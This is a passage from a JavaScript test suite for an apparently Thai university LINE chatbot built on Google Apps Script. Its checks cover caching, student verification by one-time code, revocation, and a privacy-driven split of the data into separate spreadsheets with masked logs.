  ctx.DriveApp.getFileById = id => id === 'SHEET1' ? { getSharingAccess: () => 'ANYONE_WITH_LINK' } : origFile(id);
  ctx.DriveApp.getFolderById = id => id === 'FOLDER1' ? { getSharingAccess: () => 'PRIVATE' } : origFolder(id);
  ctx.SpreadsheetApp.getUi = () => { throw new Error('no ui'); };
  const cs = ctx.checkSetup();
  ok(/❌ ชีตฐานข้อมูล.*ต้องปิด/.test(cs) && /✅ โฟลเดอร์รูปถ่ายนักศึกษา: จำกัด/.test(cs), 'checkSetup flags public sheet, private folder ok');
  ok(/ดึงประกาศจาก Drive ทุก 15 นาที: เปิดอยู่/.test(cs), 'checkSetup shows news-sync trigger');
  ctx.DriveApp.getFileById = origFile; ctx.DriveApp.getFolderById = origFolder;
}
// --- speed: cached sheet reads, token cache, lazy photo ---
{
  const raw = (events) => G.doPost({ postData: { contents: JSON.stringify({ destination: 'x', events }) }, parameter: { key: props.WEBHOOK_KEY } }).body;
  const rawApi = (action, data = {}, token = 'good') => G.doPost({ postData: { contents: JSON.stringify({ action, idToken: token, ...data }) }, parameter: {} }).body;
  verifyAs = { sub: 'U_alice', name: 'Alice' };
  for (const k in cache) delete cache[k];
  raw([textEv('ไม่ได้รับรหัสเลยค่ะ')]); raw([textEv('ตารางเรียน')]); raw([textEv('ติดต่อเรา')]); // first time: read + store
  reads.n = 0;
  raw([textEv('ไม่ได้รับรหัสเลยค่ะ')]); raw([textEv('ตารางเรียน')]); raw([textEv('ติดต่อเรา')]);
  ok(reads.n === 0, 'repeat chat replies read no sheet (cache hit)');
  ok(lastReply().messages[0].contents.type === 'carousel', 'cached contacts still render');
  // staff edits a FAQ answer → onEdit → next reply shows the new answer
  const q2 = sheets.FAQ._data.findIndex(r => r[0] === 'q2');
  sheets.FAQ._data[q2][3] = 'คำตอบใหม่จากเจ้าหน้าที่';
  ctx.onEdit();
  raw([textEv('ไม่ได้รับรหัสเลยค่ะ')]);
  ok(lastReply().messages[0].contents.body.contents[2].text === 'คำตอบใหม่จากเจ้าหน้าที่', 'staff edit shows immediately after onEdit');
  // dates survive the cache (announcement date formatting unchanged)
  sheets.Announcements._data.push([new Date('2026-12-20T03:00:00Z'), 'ทดสอบวันที่', '', '', '', true]);
  ctx.onEdit();
  raw([textEv('ประกาศคณะฯ')]); const fresh = JSON.stringify(lastReply());
  raw([textEv('ประกาศคณะฯ')]); const cached = JSON.stringify(lastReply());
  ok(fresh === cached && fresh.includes('ทดสอบวันที่') && /"text":"[^"]*2026"/.test(fresh), 'cached announcements identical (dates kept)');
  // revoke via sheet edit takes effect at once
  const ai = sheets.Students._data.findIndex(r => r[13] === 'U_alice');
  rawApi('status');
  sheets.Students._data[ai][1] = 'ระงับ'; ctx.onEdit();
  ok(rawApi('status').state === 'revoked', 'revoke visible immediately');
  sheets.Students._data[ai][1] = 'ยืนยันแล้ว'; ctx.onEdit();
  // status: 1 Students read, then cached
  rawApi('status'); reads.n = 0; rawApi('status');
  ok(reads.n === 0, 'second status call reads no sheet');
  // lite status: no photo in payload, photo fetched separately
  const lite = rawApi('status', { lite: true });
  ok(lite.state === 'verified' && lite.card.photo === '' && lite.card.photoId, 'lite status has photoId, no photo bytes');
  const ph = rawApi('photo');
  ok(ph.ok && ph.photo.startsWith('data:image/') && ph.photoId === lite.card.photoId, 'photo action returns own photo');
  verifyAs = { sub: 'U_new', name: 'N' };
  ok(rawApi('photo').error === 'not_verified', 'photo needs verified account');
  // token verification cached only when LINE gives exp
  verifyAs = { sub: 'U_alice', name: 'Alice' };
  reads.verify = 0; rawApi('status', {}, 'jwt-exp'); rawApi('status', {}, 'jwt-exp');
  ok(reads.verify === 1, 'id token verified with LINE once, then cached');
  reads.verify = 0; rawApi('status', {}, 'bad'); rawApi('status', {}, 'bad');
  ok(reads.verify === 2, 'bad tokens never cached');
  ok(rawApi('status', {}, 'x'.repeat(5000)).error === 'auth', 'over-long token rejected');
  // writes by the bot itself invalidate the cache (no onEdit for script writes)
  for (const k in cache) if (k.startsWith('otp')) delete cache[k];
  rawApi('requestOtp', { email: 'somying.j@ubu.ac.th' });
  rawApi('verifyOtp', { email: 'somying.j@ubu.ac.th', code: codeFromMail(), profile: { ...profile, cohort: '27' }, photo, lite: true });
  ok(rawApi('status', { lite: true }).card.cohort === '27', 'own write visible next request');
  // menu / triggers always read the live sheet
  reads.n = 0; ctx.getConfig_(); ctx.getConfig_();
  ok(reads.n === 2, 'outside web requests: no cache');
}
// --- PDPA: split content into a separate spreadsheet ---
{
  const triggers = [];
  ctx.ScriptApp.getProjectTriggers = () => triggers.slice();
  ctx.ScriptApp.deleteTrigger = t => triggers.splice(triggers.indexOf(t), 1);
  ctx.ScriptApp.newTrigger = fn => ({
    forSpreadsheet: id => ({ onEdit: () => ({ create: () => { const t = { getHandlerFunction: () => fn, id }; triggers.push(t); return t; } }) }),
    timeBased: () => ({ everyMinutes: () => ({ create: () => { const t = { getHandlerFunction: () => fn }; triggers.push(t); return t; } }) }),
  });
  triggers.push({ getHandlerFunction: () => 'onAnnouncementEdit' }, { getHandlerFunction: () => 'syncNewsFolder' });
  ctx.SpreadsheetApp.getUi = () => { throw new Error('no ui'); };
  const officeBefore = sheets.Config._data.find(r => r[0] === 'OFFICE_PHONE')[1];
  const annCount = sheets.Announcements._data.length;
  ctx.splitContentSheet();
  const B = books[props.CONTENT_SHEET_ID];
  ok(B && B !== spreadsheet, 'content spreadsheet created');
  ok(['FAQ', 'Announcements', 'Contacts', 'Programs', 'Settings'].every(n => B.getSheetByName(n)) && !B.getSheetByName('Sheet1'), 'content tabs in new file');
  ok(Object.keys(sheets).sort().join() === 'Config,Log,Students', 'main file keeps only Students/Config/Log');
  ok(B._sheets.Announcements._data.length === annCount, 'announcements moved intact');
  ok(!sheets.Config._data.some(r => r[0] === 'OFFICE_PHONE') && B._sheets.Settings._data.find(r => r[0] === 'OFFICE_PHONE')[1] === officeBefore, 'office settings moved to Settings');
  ok(sheets.Config._data.some(r => r[0] === 'ALLOWED_EMAIL_DOMAINS') && !B._sheets.Settings._data.some(r => r[0] === 'ALLOWED_EMAIL_DOMAINS'), 'security config stays in main file');
  ok(triggers.some(t => t.getHandlerFunction() === 'onContentEdit' && t.id === B.getId()) && !triggers.some(t => t.getHandlerFunction() === 'onAnnouncementEdit') && triggers.some(t => t.getHandlerFunction() === 'syncNewsFolder'), 'edit trigger moved to content file');
  ok(/PDPA/.test(spreadsheet._name), 'main file renamed as PDPA');
  ctx.splitContentSheet();
  ok(Object.keys(books).length === 2, 'split is idempotent');
  // bot keeps working from the content file
  verifyAs = { sub: 'U_alice', name: 'Alice' };
  hook([textEv('ติดต่อเรา')], props.WEBHOOK_KEY);
  ok(JSON.stringify(lastReply()).includes('tel:045353000'), 'contact reply uses Settings in content file');
  hook([textEv('ใช้ gmail ได้ไหม')], props.WEBHOOK_KEY);
  ok(lastReply().messages[0].type === 'flex', 'FAQ from content file');
  hook([textEv('ตารางเรียน')], props.WEBHOOK_KEY);
  ok(JSON.stringify(lastReply()).includes('LOGI'), 'schedule from content file');
  ok(api('status').state === 'verified', 'student lookup in main file');
  // staff cannot weaken security from the content file
  B._sheets.Settings._data.push(['ALLOWED_EMAIL_DOMAINS', 'gmail.com', ''], ['OFFICE_HOURS', '08:30–16:30', '']);
  for (const k in cache) if (k.startsWith('otp')) delete cache[k];
  ok(api('requestOtp', { email: 'x@gmail.com' }).error === 'email_domain', 'security keys in Settings ignored');
  hook([textEv('ติดต่อเรา')], props.WEBHOOK_KEY);
  ok(JSON.stringify(lastReply()).includes('08:30–16:30'), 'content keys in Settings applied');
  // staff edit in content file → onContentEdit: cache cleared + tick sends announcement
  const ann = B._sheets.Announcements;
  for (const k in cache) delete cache[k];
  hook([textEv('ติดต่อเรา')], props.WEBHOOK_KEY);
  B._sheets.Settings._data.filter(r => r[0] === 'OFFICE_HOURS').forEach(r => { r[1] = '09:00–15:00'; });
  ann._data.push(['2026-12-21', 'ประกาศจากไฟล์เนื้อหา', '', '', '', true]);
  sheets.Config._data.filter(r => r[0] === 'AUTO_ANNOUNCE_TO').forEach(r => { r[1] = 'ทุกคน'; });
  const before = sent.line.length;
  ctx.onContentEdit({ range: { getSheet: () => ann, getRow: () => ann._data.length, getColumn: () => 6, getNumRows: () => 1, getNumColumns: () => 1 }, source: { toast() {} } });
  ok(sent.line.slice(before).some(x => x.url.endsWith('/broadcast') && JSON.stringify(x.body).includes('ประกาศจากไฟล์เนื้อหา')), 'tick in content file broadcasts');
  G.doPost({ postData: { contents: JSON.stringify({ destination: 'x', events: [textEv('ติดต่อเรา')] }) }, parameter: { key: props.WEBHOOK_KEY } });
  ok(JSON.stringify(lastReply()).includes('09:00–15:00'), 'content edit visible without main-file onEdit');
  // Log no longer stores full email / student id
  for (const k in cache) if (k.startsWith('otp')) delete cache[k];
  verifyAs = { sub: 'U_mask', name: 'M' };
  api('requestOtp', { email: 'mask.test@ubu.ac.th' });
  api('verifyOtp', { email: 'mask.test@ubu.ac.th', code: codeFromMail(), profile: { ...profile, studentId: '6677777123' }, photo });
  const logs = sheets.Log._data.map(r => r.join(' ')).join('\n');
  ok(logs.includes('ma***@ubu.ac.th') && logs.includes('66***123') && !logs.includes('mask.test@') && !logs.includes('6677777123'), 'log masks email + student id');
  ok(G.readRows_('Students').some(r => r.email === 'mask.test@ubu.ac.th'), 'Students still has full data');
  // menu send in split mode asks for row number
  const ui = { ButtonSet: { YES_NO_CANCEL: 'ync', OK_CANCEL: 'oc' }, Button: { YES: 'YES', NO: 'NO', CANCEL: 'CANCEL', CLOSE: 'CLOSE', OK: 'OK' },
    prompt: () => ({ getSelectedButton: () => 'OK', getResponseText: () => String(ann._data.length) }), alert: (...a) => a.length > 2 ? 'NO' : 'OK' };
  ctx.SpreadsheetApp.getUi = () => ui; ctx.SpreadsheetApp.getActiveSheet = () => sheets.Students;
  const b2 = sent.line.length;
  ctx.sendAnnouncementForSelectedRow();
  ok(sent.line.slice(b2).some(x => x.url.endsWith('/multicast')), 'admin menu sends by row number from content file');
  ctx.SpreadsheetApp.getUi = () => { throw new Error('no ui'); };
  ok(/แยกไฟล์เนื้อหาแล้ว/.test(ctx.checkSetup()), 'checkSetup shows split');
  ctx.setup();
  ok(Object.keys(sheets).sort().join() === 'Config,Log,Students' && B.getSheetByName('Settings'), 'setup after split does not recreate content tabs in main file');
}
console.log('PASS', n, 'checks');
